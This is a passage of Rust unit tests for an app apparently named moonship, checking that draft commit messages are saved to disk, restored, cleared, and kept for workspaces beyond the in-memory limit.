    left.form = Some(Form::amending("0123456789".into()));
    let form = left.form.as_mut().unwrap();
    form.text = Editor::commit("Start over".into());
    form.edited();
    left.keep_words();
    assert_eq!(next().as_deref(), Some("Draw less\n\nHalf a word"));
    // One of a commit in several has what was typed for this one alone under
    // it, which waits as well.
    left.give_words("In both");
    left.keep_words();
    let mut then = here().with_kept_words();
    let own = |work: &Work| work.own.iter().map(|own| own.field.value.clone()).collect::<Vec<_>>();
    assert_eq!((next().as_deref(), own(&then)), (Some("In both"), vec!["Draw less\n\nHalf a word".into()]));
    then.give_words("In both #12");
    assert_eq!(own(&then), own(&left));
    left.clear_of("In both");
    left.keep_words();
    assert_eq!((next().as_deref(), own(&here().with_kept_words())), (Some("Draw less\n\nHalf a word"), vec![]));
    let kept_at = kept::path(WORDS, &["local", ID]).unwrap();
    let large = kept::MOST + 1;
    std::fs::File::create(&kept_at).unwrap().set_len(large).unwrap();
    left.keep_words();
    assert_eq!((std::fs::metadata(&kept_at).unwrap().len(), next()), (large, None));
    kept::TESTS.with(|t| *t.borrow_mut() = None);
    let _ = std::fs::remove_dir_all(&folder);
}

/// What is written for the commit of a workspace nobody looked at for long
/// is on the disk, also as what another window has comes to it: each is
/// there again at the next look.
#[test]
fn what_is_written_for_more_commits_than_are_held_waits_on_the_disk() {
    use crate::app::kept;
    let folder = std::env::temp_dir().join(format!("moonship-commit-words-many-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&folder);
    kept::TESTS.with(|t| *t.borrow_mut() = Some(folder.clone()));
    let one = files_of(&[file("a", 'M', true, false)]);
    let here = |id: &str| Work { id: id.into(), ..work(state(&[("next", "\"commit\""), ("files", "1"), ("changes", &one)]), None) };
    let written = |n: usize| {
        let mut work = here(&format!("w{n}"));
        let form = work.form.as_mut().unwrap();
        form.text = Editor::commit(format!("Draw {n} less"));
        form.edited();
        work
    };
    let mut shipping = Shipping { works: (0..KEPT).map(written).collect(), ..Shipping::default() };
    shipping.join(Part { works: vec![written(KEPT), written(KEPT + 1)], ..Part::default() }, false);
    assert_eq!(shipping.works.len(), KEPT);
    let next = |n: usize| here(&format!("w{n}")).with_kept_words().draft.map(|draft| draft.field.value);
    for n in 0..KEPT + 2 {
        let id = format!("w{n}");
        let held = shipping.works.iter().any(|work| work.id == id);
        assert_eq!(next(n), (!held).then(|| format!("Draw {n} less")), "{id}");
    }
    kept::TESTS.with(|t| *t.borrow_mut() = None);
    let _ = std::fs::remove_dir_all(&folder);
}
